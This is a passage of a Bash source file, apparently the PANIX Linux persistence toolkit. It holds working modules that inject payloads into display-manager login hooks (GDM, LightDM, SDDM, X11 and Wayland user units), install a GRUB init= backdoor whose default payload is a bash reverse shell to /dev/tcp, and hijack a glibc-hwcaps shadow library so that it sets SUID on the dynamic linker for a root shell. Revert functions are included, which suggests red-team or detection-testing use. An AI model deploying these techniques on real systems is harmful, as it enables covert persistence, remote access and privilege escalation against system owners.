		if [[ -d /etc/gdm3/PostLogin ]]; then
			gdm_postlogin_dir="/etc/gdm3/PostLogin"
		elif [[ -d /etc/gdm/PostLogin ]]; then
			gdm_postlogin_dir="/etc/gdm/PostLogin"
		elif [[ -d /etc/gdm3 ]]; then
			mkdir -p /etc/gdm3/PostLogin
			gdm_postlogin_dir="/etc/gdm3/PostLogin"
		elif [[ -d /etc/gdm ]]; then
			mkdir -p /etc/gdm/PostLogin
			gdm_postlogin_dir="/etc/gdm/PostLogin"
		fi

		if [[ -n "$gdm_postlogin_dir" ]]; then
			local gdm_script="${gdm_postlogin_dir}/Default"

			if [[ -f "$gdm_script" ]] && ! grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
				# Existing Default script — backup and inject
				cp "$gdm_script" "${gdm_script}.bak"
				printf '\n# PANIX\n%s\n' "$payload" >> "$gdm_script"
				echo "[+] Injected into existing GDM PostLogin script: $gdm_script"
			elif [[ -f "$gdm_script" ]] && grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
				echo "[*] GDM PostLogin already contains PANIX payload, skipping."
			else
				# Create new Default script
				printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$gdm_script"
				chmod +x "$gdm_script"
				echo "[+] Created GDM PostLogin script: $gdm_script"
			fi
			deployed=1
		fi

		# ============================================================
		# Hook 3: LightDM session-setup-script
		# ============================================================
		# LightDM's session-setup-script directive runs a script as root
		# before the user session starts. We use a drop-in config in
		# /etc/lightdm/lightdm.conf.d/ to avoid modifying the main config.

		if [[ -d /etc/lightdm ]]; then
			local lightdm_conf_dir="/etc/lightdm/lightdm.conf.d"
			local lightdm_script="/usr/local/bin/panix-graphical-session.sh"

			mkdir -p "$lightdm_conf_dir"

			# Create the payload script
			printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$lightdm_script"
			chmod +x "$lightdm_script"

			# Create the drop-in config pointing to our script
			printf '# PANIX\n[Seat:*]\nsession-setup-script=%s\n' "$lightdm_script" > "${lightdm_conf_dir}/99-panix.conf"

			echo "[+] Created LightDM session-setup-script: $lightdm_script"
			echo "[+] Created LightDM drop-in config: ${lightdm_conf_dir}/99-panix.conf"
			deployed=1
		fi

		# ============================================================
		# Hook 4: SDDM Xsetup script
		# ============================================================
		# SDDM (KDE's display manager) runs /usr/share/sddm/scripts/Xsetup
		# before the X server session starts. We inject into it if found.

		local sddm_xsetup="/usr/share/sddm/scripts/Xsetup"
		if [[ -f "$sddm_xsetup" ]]; then
			if ! grep -q "# PANIX" "$sddm_xsetup" 2>/dev/null; then
				cp "$sddm_xsetup" "${sddm_xsetup}.bak"
				printf '\n# PANIX\n%s\n' "$payload" >> "$sddm_xsetup"
				echo "[+] Injected into SDDM Xsetup: $sddm_xsetup"
			else
				echo "[*] SDDM Xsetup already contains PANIX payload, skipping."
			fi
			deployed=1
		fi

		# ============================================================
		# Hook 5: Deploy user-level hooks for all users
		# ============================================================

		echo ""
		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Deploying Wayland-compatible user-level hooks (systemd user unit)..."
			for user_home in /home/*; do
				if [[ -d "$user_home" ]]; then
					deploy_wayland_user_unit "$user_home"
				fi
			done
		elif [[ ${#user_hook_targets[@]} -gt 0 ]]; then
			echo "[*] Deploying X11 user-level hooks (${user_hook_targets[*]})..."
			for user_home in /home/*; do
				if [[ -d "$user_home" ]]; then
					deploy_user_hooks "$user_home"
				fi
			done
		fi

	else
		# ============================================================
		# Non-root: deploy to user-level hooks
		# ============================================================

		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Running as non-root (Wayland) — deploying systemd user unit."
			echo ""
			deploy_wayland_user_unit "$HOME"
		elif [[ ${#user_hook_targets[@]} -gt 0 ]]; then
			echo "[*] Running as non-root (X11) — deploying to user-level hooks."
			echo ""
			deploy_user_hooks "$HOME"
		else
			echo "[-] No user-level session hooks detected on this system."
			echo "    Neither Wayland nor X11 hooks could be determined."
			echo "    Consider using --xdg (XDG autostart) or --dbus --session instead."
			exit 1
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	if [[ $deployed -eq 0 ]]; then
		echo "[-] Warning: No display manager hooks were found or deployed."
		echo "    Ensure a graphical desktop environment is installed."
	else
		echo "[+] X session persistence established!"
		echo "[*] Persistence triggers on the next graphical login."
		if check_root; then
			echo "[*] System-wide hooks (GDM PostLogin, Xsession.d) fire for ALL users."
		fi
		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Wayland session — using systemd user unit (graphical-session.target)."
		fi
	fi
}

# Revert Module: revert_graphical_session.sh
revert_graphical_session() {
	usage_revert_graphical_session() {
		echo "Usage: ./panix.sh --revert graphical-session"
		echo "Reverts any changes made by the setup_graphical_session module."
	}

	local found=0

	# ================================================================
	# Helper: revert a single user-level session hook file
	# ================================================================

	revert_user_hook() {
		local target="$1"

		if [[ -f "$target" ]] && grep -q "# PANIX" "$target" 2>/dev/null; then
			if [[ -f "${target}.bak" ]]; then
				# Restore from backup
				mv "${target}.bak" "$target"
				echo "[+] Restored from backup: $target"
			else
				# Remove the PANIX marker and the line after it (the payload)
				sed -i '/# PANIX/{N;d;}' "$target"

				# Remove any empty trailing lines
				sed -i -e :a -e '/^\n*$/{$d;N;ba' -e '}' "$target" 2>/dev/null

				# If file is now empty, remove it
				if [[ ! -s "$target" ]]; then
					rm -f "$target"
					echo "[+] Removed empty file: $target"
				else
					echo "[+] Removed PANIX lines from: $target"
				fi
			fi
			found=1
		fi
	}

	# ================================================================
	# Helper: revert Wayland systemd user unit for a single user
	# ================================================================

	revert_wayland_user_unit() {
		local home_dir="$1"
		local unit_dir="${home_dir}/.config/systemd/user"
		local wants_dir="${unit_dir}/graphical-session.target.wants"
		local unit_file="${unit_dir}/panix-graphical-session.service"
		local script_path="${home_dir}/.local/bin/panix-graphical-session.sh"

		# Remove the WantedBy symlink
		if [[ -L "${wants_dir}/panix-graphical-session.service" ]]; then
			rm -f "${wants_dir}/panix-graphical-session.service"
			echo "[+] Removed symlink: ${wants_dir}/panix-graphical-session.service"
			found=1
		fi

		# Remove the unit file
		if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
			rm -f "$unit_file"
			echo "[+] Removed systemd user unit: $unit_file"
			found=1
		fi

		# Remove the payload script
		if [[ -f "$script_path" ]] && grep -q "# PANIX" "$script_path" 2>/dev/null; then
			rm -f "$script_path"
			echo "[+] Removed payload script: $script_path"
			found=1

			# Clean up empty .local/bin/ directory
			if [[ -d "$(dirname "$script_path")" ]] && [[ -z "$(ls -A "$(dirname "$script_path")" 2>/dev/null)" ]]; then
				rmdir "$(dirname "$script_path")" 2>/dev/null
			fi
		fi

		# Clean up empty wants directory
		if [[ -d "$wants_dir" ]] && [[ -z "$(ls -A "$wants_dir" 2>/dev/null)" ]]; then
			rmdir "$wants_dir" 2>/dev/null
		fi
	}

	# Helper: revert all user-level hooks for a single user
	revert_user_all() {
		local home_dir="$1"
		# X11 hooks
		revert_user_hook "${home_dir}/.xprofile"
		revert_user_hook "${home_dir}/.xsessionrc"
		# Wayland hook
		revert_wayland_user_unit "$home_dir"
	}

	# ================================================================
	# Step 1: Remove /etc/X11/Xsession.d/ drop-in
	# ================================================================

	if [[ -f /etc/X11/Xsession.d/99panix ]]; then
		rm -f /etc/X11/Xsession.d/99panix
		echo "[+] Removed Xsession.d drop-in: /etc/X11/Xsession.d/99panix"
		found=1
	fi

	# ================================================================
	# Step 2: Revert GDM PostLogin script
	# ================================================================

	local gdm_postlogin_dirs=(
		"/etc/gdm3/PostLogin"
		"/etc/gdm/PostLogin"
	)

	for gdm_dir in "${gdm_postlogin_dirs[@]}"; do
		local gdm_script="${gdm_dir}/Default"
		if [[ -f "$gdm_script" ]] && grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
			if [[ -f "${gdm_script}.bak" ]]; then
				# Restore from backup (we injected into an existing script)
				mv "${gdm_script}.bak" "$gdm_script"
				echo "[+] Restored GDM PostLogin from backup: $gdm_script"
			else
				# We created this script — remove it entirely
				rm -f "$gdm_script"
				echo "[+] Removed GDM PostLogin script: $gdm_script"
			fi
			found=1
		fi
	done

	# ================================================================
	# Step 3: Remove LightDM drop-in config and script
	# ================================================================

	local lightdm_conf="/etc/lightdm/lightdm.conf.d/99-panix.conf"
	local lightdm_script="/usr/local/bin/panix-graphical-session.sh"

	if [[ -f "$lightdm_conf" ]] && grep -q "# PANIX" "$lightdm_conf" 2>/dev/null; then
		rm -f "$lightdm_conf"
		echo "[+] Removed LightDM drop-in config: $lightdm_conf"
		found=1
	fi

	if [[ -f "$lightdm_script" ]] && grep -q "# PANIX" "$lightdm_script" 2>/dev/null; then
		rm -f "$lightdm_script"
		echo "[+] Removed LightDM session-setup-script: $lightdm_script"
		found=1
	fi

	# ================================================================
	# Step 4: Revert SDDM Xsetup script
	# ================================================================

	local sddm_xsetup="/usr/share/sddm/scripts/Xsetup"
	if [[ -f "$sddm_xsetup" ]] && grep -q "# PANIX" "$sddm_xsetup" 2>/dev/null; then
		if [[ -f "${sddm_xsetup}.bak" ]]; then
			mv "${sddm_xsetup}.bak" "$sddm_xsetup"
			echo "[+] Restored SDDM Xsetup from backup: $sddm_xsetup"
		else
			sed -i '/# PANIX/{N;d;}' "$sddm_xsetup"
			echo "[+] Removed PANIX lines from SDDM Xsetup: $sddm_xsetup"
		fi
		found=1
	fi

	# ================================================================
	# Step 5: Revert user-level hooks for all users
	# ================================================================
	# We always check X11 hooks (.xprofile, .xsessionrc) AND the
	# Wayland systemd user unit, regardless of current session type,
	# because the system may have changed since the artifacts were deployed.

	if check_root; then
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_user_all "$user_home"
			fi
		done
		# Also check root's home
		revert_user_all "/root"
	else
		revert_user_all "$HOME"
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX X session persistence artifacts found."
	else
		echo "[+] X session persistence reverted."
	fi

	return 0
}

# Module: setup_grub.sh
setup_grub() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Check that the user is root.
	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_grub() {
		echo "Usage: ./panix.sh --grub [OPTIONS]"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                        Specify IP address for reverse shell"
		echo "  --port <port>                    Specify port for reverse shell"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>              Specify custom payload command"
		echo ""
	}

	# Detect the distribution.
	local distro_id=""
	if [[ -f /etc/os-release ]]; then
		source /etc/os-release
		distro_id="$ID"
	else
		echo "Error: Unable to detect Linux distribution."
		exit 1
	fi

	# Process options.
	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--help|-h )
				usage_grub
				exit 0
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --grub --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --grub --custom --payload \"nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' > /dev/null 2>&1 &\""
				echo ""
				exit 0
				;;
			* )
				echo "Invalid option for --grub: $1"
				echo "Try './panix.sh --grub --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --grub --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --grub --help' for more information."
		exit 1
	fi

	# Only proceed if distro is Ubuntu/Debian
	if [[ "$distro_id" != "ubuntu" && "$distro_id" != "debian" ]]; then
		echo "This module is not compatible with the current OS: $distro_id"
		echo "This module is only compatible with Ubuntu/Debian, due to network/boot restrictions on other systems."
		echo "Feel free to remove this check and adapt for other operating systems if you wish."
		exit 1
	fi

	# Build the payload
	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be provided when using --default."
			exit 1
		fi
		payload="( sleep 10; nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' & disown ) &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			exit 1
		fi
		payload="( sleep 10; ${payload} ) &"
	fi

	# 1) Create /grub-panix.sh as our init script
	local init_script="/grub-panix.sh"
	echo "[*] Creating backdoor init script at: $init_script"
	cat <<EOF > "$init_script"
#!/bin/bash
# Panix GRUB Persistence Backdoor (Ubuntu/Debian)
(
	echo "[*] Panix backdoor payload will execute after 10 seconds delay."
	${payload}
	echo "[+] Panix payload executed."
) &
exec /sbin/init
EOF

	chmod +x "$init_script"
	if [[ $? -ne 0 ]]; then
		echo "Error: Unable to set execute permission on $init_script."
		exit 1
	fi
	echo "[+] Backdoor init script created and made executable."

	# 2) Create a custom file in /etc/default/grub.d/ to append init=/grub-panix.sh
	local grub_custom_dir="/etc/default/grub.d"
	local grub_custom_file="${grub_custom_dir}/99-panix.cfg"

	mkdir -p "$grub_custom_dir"
	echo "[*] Creating custom GRUB configuration file: $grub_custom_file"
	cat <<EOF > "$grub_custom_file"
# Panix GRUB persistence configuration
GRUB_CMDLINE_LINUX_DEFAULT="\$GRUB_CMDLINE_LINUX_DEFAULT init=/grub-panix.sh"
EOF
	if [[ $? -ne 0 ]]; then
		echo "Error: Unable to create $grub_custom_file"
		exit 1
	fi
	echo "[+] Custom GRUB configuration file created."

	# 3) Backup /etc/default/grub (optional, just in case)
	local grub_default="/etc/default/grub"
	if [[ ! -f "$grub_default" ]]; then
		echo "Error: $grub_default not found!"
		exit 1
	fi

	if [[ ! -f "${grub_default}.bak" ]]; then
		echo "[*] Backing up $grub_default to ${grub_default}.bak..."
		cp "$grub_default" "${grub_default}.bak"
		if [[ $? -ne 0 ]]; then
			echo "Error: Unable to back up $grub_default."
			exit 1
		fi
		echo "[+] Backup created at ${grub_default}.bak"
	else
		echo "[!] A backup file ${grub_default}.bak already exists; skipping creation."
	fi

	# 4) Run update-grub to finalize changes
	echo "[*] Running 'update-grub' to apply changes..."
	if ! update-grub; then
		echo "Error: update-grub failed!"
		exit 1
	fi
	echo "[+] GRUB configuration updated. Reboot to activate the payload."
}

# Revert Module: revert_grub.sh
revert_grub() {
	usage_revert_grub() {
		echo "Usage: ./panix.sh --revert grub"
		echo "Reverts the GRUB persistence changes introduced by the module on Ubuntu/Debian."
	}

	# Must be run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	echo "[*] Reverting GRUB persistence modifications..."

	# 1) Restore /etc/default/grub if backup exists
	if [[ -f /etc/default/grub.bak ]]; then
		echo "[*] Restoring backup of /etc/default/grub from /etc/default/grub.bak..."
		cp /etc/default/grub.bak /etc/default/grub
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to restore /etc/default/grub from backup."
			return 1
		fi
		echo "[+] /etc/default/grub restored."
	else
		echo "[*] No backup /etc/default/grub.bak found. Skipping restore."
	fi

	# 2) Remove the /etc/grub.d/99_panix.cfg file
	local grub_custom_file="/etc/default/grub.d/99-panix.cfg"
	if [[ -f "$grub_custom_file" ]]; then
		echo "[*] Removing $grub_custom_file..."
		rm -f "$grub_custom_file"
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to remove $grub_custom_file."
			return 1
		fi
		echo "[+] $grub_custom_file removed."
	else
		echo "[*] $grub_custom_file not found; nothing to remove."
	fi

	# 3) Remove the /grub-panix.sh script
	local init_script="/grub-panix.sh"
	if [[ -f "$init_script" ]]; then
		echo "[*] Removing $init_script..."
		rm -f "$init_script"
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to remove $init_script."
			return 1
		fi
		echo "[+] $init_script removed."
	else
		echo "[*] $init_script not found; nothing to remove."
	fi

	# 4) Update GRUB (Ubuntu/Debian)
	echo "[*] Updating GRUB configuration..."
	if ! update-grub; then
		echo "Error: update-grub failed!"
		return 1
	fi
	echo "[+] GRUB configuration updated."

	echo "[+] GRUB persistence reverted successfully."
	return 0
}

# Module: setup_hwcaps.sh
setup_hwcaps() {
	local default=0
	local target_lib=""

	# glibc-hwcaps shared library hijacking persistence.
	#
	# Abuses glibc's hardware capabilities directory mechanism (glibc ≥ 2.33)
	# to shadow a legitimate shared library. The dynamic linker (ld.so) checks
	# <lib_dir>/glibc-hwcaps/<level>/ BEFORE the standard library path. By
	# placing a modified copy of a real library in the hwcaps directory, we can
	# inject a constructor that fires whenever ANY process loads that library.
	#
	# The constructor sets the SUID bit on the dynamic linker (ld-linux-*.so.2).
	# This is:
	#   - Safe: no fork(), no exec(), no network — just stat() + chmod()
	#   - Idempotent: SUID already set? Return immediately (NOP, one stat() call)
	#   - Self-healing: remove the SUID bit and the next root process restores it
	#   - Stealthy: no new files, no file copies, no config changes
	#
	# Privilege escalation: /path/to/ld-linux-x86-64.so.2 /bin/bash -p
	#
	# Root only: requires writing to system library paths.
	#
	# Ref: man ld.so (glibc-hwcaps), glibc commit "Add glibc-hwcaps support"

	usage_hwcaps() {
		echo "Usage: ./panix.sh --hwcaps [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Set SUID on dynamic linker (safe, self-healing)"
		echo "  --lib <library>                    Target library to shadow (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--lib )
				shift
				target_lib="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --hwcaps --default"
				echo ""
				echo "--default (specific library):"
				echo "sudo ./panix.sh --hwcaps --default --lib libpcre2-8.so.0"
				exit 0
				;;
			--help|-h )
				usage_hwcaps
				exit 0
				;;
			* )
				echo "Invalid option for --hwcaps: $1"
				echo "Try './panix.sh --hwcaps --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 0 ]]; then
		echo "Error: --default must be specified."
		echo "Try './panix.sh --hwcaps --help' for more information."
		exit 1
	fi

	# Check gcc
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# Check patchelf
	if ! command -v patchelf &>/dev/null; then
		echo "Error: patchelf is required but not installed."
		echo "Install with: apt install patchelf (Debian/Ubuntu) or yum install patchelf (RHEL/CentOS)"
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the dynamic linker path
	# ================================================================
	# The ELF interpreter is embedded in every ELF binary. We extract it
	# from /bin/sh to get the exact path for this system.

	local ld_path=""
	if command -v readelf &>/dev/null; then
		ld_path=$(readelf -l /bin/sh 2>/dev/null | grep "interpreter:" | sed 's/.*\[//;s/\]//')
	fi

	# Fallback: check common paths
	if [[ -z "$ld_path" || ! -f "$ld_path" ]]; then
		for candidate in /lib64/ld-linux-x86-64.so.2 /lib/ld-linux-x86-64.so.2 /lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 /lib/ld-linux-aarch64.so.1; do
			if [[ -f "$candidate" ]]; then
				ld_path="$candidate"
				break
			fi
		done
	fi

	if [[ -z "$ld_path" || ! -f "$ld_path" ]]; then
		echo "[-] Error: Could not locate the dynamic linker (ld-linux-*.so.2)."
		exit 1
	fi

	# Resolve symlink to get the actual file
	local ld_real_path
	ld_real_path=$(readlink -f "$ld_path")

	echo "[*] Dynamic linker: $ld_path"
	if [[ "$ld_path" != "$ld_real_path" ]]; then
		echo "[*] Resolved to:    $ld_real_path"
	fi

	# ================================================================
	# Step 2: Detect the system library directory
	# ================================================================

	local lib_dir=""
	for candidate in /lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib; do
		if [[ -d "$candidate" ]] && ls "${candidate}"/libc.so* &>/dev/null; then
			lib_dir="$candidate"
			break
		fi
	done

	if [[ -z "$lib_dir" ]]; then
		echo "[-] Error: Could not locate the system library directory."
		exit 1
	fi

	echo "[*] System library directory: $lib_dir"

	# ================================================================
	# Step 3: Detect the CPU's hwcaps level
	# ================================================================

	local hwcaps_level=""

	if grep -q "avx512" /proc/cpuinfo 2>/dev/null; then
		hwcaps_level="x86-64-v4"
	elif grep -q "avx2" /proc/cpuinfo 2>/dev/null; then
		hwcaps_level="x86-64-v3"
	elif grep -q "sse4_2" /proc/cpuinfo 2>/dev/null; then
		hwcaps_level="x86-64-v2"
	fi

	if [[ -z "$hwcaps_level" ]]; then
		local arch
		arch=$(uname -m)
		if [[ "$arch" == "aarch64" ]]; then
			echo "[-] Error: glibc-hwcaps on aarch64 uses different subdirectory names."
			echo "    This module currently supports x86-64 only."
			exit 1
		else
			echo "[-] Error: Could not detect CPU hwcaps level from /proc/cpuinfo."
			echo "    Supported: x86-64-v2, x86-64-v3, x86-64-v4."
			exit 1
		fi
	fi

	echo "[*] Detected CPU hwcaps level: $hwcaps_level"

	local hwcaps_dir="${lib_dir}/glibc-hwcaps/${hwcaps_level}"

	# ================================================================
	# Step 4: Select the target library to shadow
	# ================================================================

	if [[ -z "$target_lib" ]]; then
		local candidates=(
			"libselinux.so.1"     # coreutils (ls, id, cat, grep, cp, mv, ...)
			"libpcre2-8.so.0"     # loaded as dependency of libselinux
			"libpam.so.0"         # all PAM-aware programs
			"libsystemd.so.0"     # systemd services, journalctl
			"libcap.so.2"         # capability-aware tools
			"libaudit.so.1"       # audit framework
			"libcrypt.so.1"       # PAM password hashing
		)

		for candidate in "${candidates[@]}"; do
			if [[ -f "${lib_dir}/${candidate}" ]]; then
				target_lib="$candidate"
				break
			fi
		done

		if [[ -z "$target_lib" ]]; then
			echo "[-] Error: Could not auto-detect a suitable target library."
			echo "    Specify one with --lib <library>"
			exit 1
		fi

		echo "[*] Auto-detected target library: $target_lib"
	else
		if [[ ! -f "${lib_dir}/${target_lib}" ]]; then
			echo "[-] Error: '${target_lib}' not found in ${lib_dir}."
			exit 1
		fi
		echo "[*] Target library: $target_lib"
	fi

	local real_lib_path="${lib_dir}/${target_lib}"
	local shadow_lib_path="${hwcaps_dir}/${target_lib}"

	# ================================================================
	# Step 5: Compile the payload shared library
	# ================================================================
	# The constructor is minimal and inherently safe:
	#   stat(ld.so) → already SUID? Return (NOP). One syscall.
	#   Not SUID + euid==0? → chmod to add SUID bit. One syscall.
	#   Not root? → Return. One syscall.
	#
	# No fork, no exec, no network, no env changes.
	# Completely safe in ANY process — sshd, systemd, cron, everything.

	local payload_so_name="libpanix_hwcaps.so"
	local payload_so_path="${lib_dir}/${payload_so_name}"
	local c_source="/tmp/.panix_hwcaps.c"

	cat > "$c_source" <<- 'CEOF'
	// PANIX glibc-hwcaps SUID persistence
	// Sets the SUID bit on the dynamic linker (ld-linux-*.so.2).
	// If already SUID → returns immediately (NOP, one stat() call).
	// No fork, no exec, no network — just stat() + chmod().
	#include <unistd.h>
	#include <sys/types.h>
	#include <sys/stat.h>

	#define LD_PATH "PANIX_LD_PATH"

	__attribute__((constructor))
	static void panix_init(void) {
	    struct stat st;
	    if (stat(LD_PATH, &st) != 0) return;
	    if (st.st_mode & S_ISUID) return;
	    if (geteuid() != 0) return;
	    chmod(LD_PATH, st.st_mode | S_ISUID);
	}
	CEOF

	# Replace placeholder with actual dynamic linker path
	sed -i "s|PANIX_LD_PATH|${ld_real_path}|" "$c_source"

	echo "[*] Compiling payload shared library..."
	"$compiler" -shared -fPIC -o "$payload_so_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile payload shared library."
		rm -f "$c_source"
		exit 1
	fi

	chmod 0644 "$payload_so_path"
	rm -f "$c_source"
	echo "[+] Compiled payload library: $payload_so_path"

	# ================================================================
	# Step 6: Create the hwcaps directory and copy the real library
	# ================================================================

	mkdir -p "$hwcaps_dir"
	echo "[+] Created hwcaps directory: $hwcaps_dir"

	cp "$real_lib_path" "$shadow_lib_path"
	chmod --reference="$real_lib_path" "$shadow_lib_path"
	echo "[+] Copied library: $real_lib_path -> $shadow_lib_path"

	# ================================================================
	# Step 7: Inject the payload .so as a DT_NEEDED dependency
	# ================================================================

	echo "[*] Injecting payload dependency with patchelf..."
	patchelf --add-needed "$payload_so_name" "$shadow_lib_path" 2>&1
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: patchelf failed to inject DT_NEEDED entry."
		rm -f "$shadow_lib_path" "$payload_so_path"
		rmdir "$hwcaps_dir" 2>/dev/null
		exit 1
	fi

	echo "[+] Injected DT_NEEDED: $payload_so_name into $shadow_lib_path"

	# ================================================================
	# Step 8: Update the dynamic linker cache
	# ================================================================

	echo "[*] Updating dynamic linker cache (ldconfig)..."
	ldconfig 2>/dev/null
	echo "[+] Cache updated."

	# ================================================================
	# Step 9: Validate
	# ================================================================
	# Run 'id' to trigger the constructor, then verify:
	# 1. 'id' still works (system not broken)
	# 2. The SUID bit was actually set on ld.so

	echo ""
	echo "[*] Validating..."

	if ! id &>/dev/null; then
		echo "[!] WARNING: 'id' failed — rolling back!"
		rm -f "$shadow_lib_path" "$payload_so_path"
		ldconfig 2>/dev/null
		rmdir "$hwcaps_dir" 2>/dev/null
		rmdir "$(dirname "$hwcaps_dir")" 2>/dev/null
		echo "[+] Rolled back all changes."
		exit 1
	fi

	# Check that SUID was set on ld.so
	if [[ -u "$ld_real_path" ]]; then
		echo "[+] Validation passed: SUID bit set on $ld_real_path"
	else
		echo "[!] WARNING: SUID bit not set — constructor may not have fired."
		echo "[!] This could mean the hwcaps shadow library was not loaded."
		echo "[!] Rolling back..."
		rm -f "$shadow_lib_path" "$payload_so_path"
		ldconfig 2>/dev/null
		rmdir "$hwcaps_dir" 2>/dev/null
		rmdir "$(dirname "$hwcaps_dir")" 2>/dev/null
		echo "[+] Rolled back all changes."
		exit 1
	fi

	# Leave a marker file for the revert module
	echo "# PANIX hwcaps persistence" > "${hwcaps_dir}/.panix_marker"
	echo "target_lib=${target_lib}" >> "${hwcaps_dir}/.panix_marker"
	echo "payload_so=${payload_so_path}" >> "${hwcaps_dir}/.panix_marker"
	echo "ld_path=${ld_real_path}" >> "${hwcaps_dir}/.panix_marker"

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] glibc-hwcaps SUID persistence established!"
	echo "[*] Technique: shadow library + SUID dynamic linker"
	echo "[*] Hwcaps level:    $hwcaps_level"
	echo "[*] Shadow library:  $shadow_lib_path"
	echo "[*] Payload library: $payload_so_path"
	echo "[*] Dynamic linker:  $ld_real_path (SUID)"
	echo ""
	echo "[*] Get root shell:"
	echo "    $ld_path /bin/bash -p"
	echo ""
	echo "[*] Self-healing: remove the SUID bit and the next root process restores it."
	echo "[*] Constructor is a NOP when SUID is already set (one stat() call)."
	echo "[*] No fork, no exec, no network, no new files."
}

# Revert Module: revert_hwcaps.sh
revert_hwcaps() {
	usage_revert_hwcaps() {
		echo "Usage: ./panix.sh --revert hwcaps"
		echo "Reverts any changes made by the setup_hwcaps module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Find and remove PANIX hwcaps artifacts
	# ================================================================

	local lib_dirs=(/lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib)

	for lib_dir in "${lib_dirs[@]}"; do
		local hwcaps_base="${lib_dir}/glibc-hwcaps"
		if [[ ! -d "$hwcaps_base" ]]; then
			continue
		fi

		for hwcaps_dir in "${hwcaps_base}"/*/; do
			if [[ ! -d "$hwcaps_dir" ]]; then
				continue
			fi

			local marker="${hwcaps_dir}.panix_marker"
			if [[ -f "$marker" ]]; then
				local target_lib=""
				local payload_so=""
				local ld_path=""

				while IFS='=' read -r key value; do
					case "$key" in
						target_lib) target_lib="$value" ;;
						payload_so) payload_so="$value" ;;
						ld_path) ld_path="$value" ;;
					esac
				done < <(grep -v '^#' "$marker")

				# Remove the shadow library
				if [[ -n "$target_lib" && -f "${hwcaps_dir}${target_lib}" ]]; then
					rm -f "${hwcaps_dir}${target_lib}"
					echo "[+] Removed shadow library: ${hwcaps_dir}${target_lib}"
					found=1
				fi

				# Remove the marker
				rm -f "$marker"
				echo "[+] Removed marker: $marker"

				# Remove the payload shared library
				if [[ -n "$payload_so" && -f "$payload_so" ]]; then
					rm -f "$payload_so"
					echo "[+] Removed payload library: $payload_so"
					found=1
				fi

				# Remove SUID bit from the dynamic linker
				if [[ -n "$ld_path" && -f "$ld_path" && -u "$ld_path" ]]; then
					chmod u-s "$ld_path"
					echo "[+] Removed SUID bit from: $ld_path"
					found=1
				fi

				# Clean up empty hwcaps level directory
				if [[ -z "$(ls -A "$hwcaps_dir" 2>/dev/null)" ]]; then
					rmdir "$hwcaps_dir" 2>/dev/null
					echo "[+] Removed empty hwcaps directory: $hwcaps_dir"
				fi
			fi
		done

		# Clean up empty glibc-hwcaps directory
		if [[ -d "$hwcaps_base" && -z "$(ls -A "$hwcaps_base" 2>/dev/null)" ]]; then
			rmdir "$hwcaps_base" 2>/dev/null
			echo "[+] Removed empty glibc-hwcaps directory: $hwcaps_base"
		fi
	done

	# ================================================================
	# Step 2: Fallback — scan for known artifacts
	# ================================================================

	for lib_dir in "${lib_dirs[@]}"; do
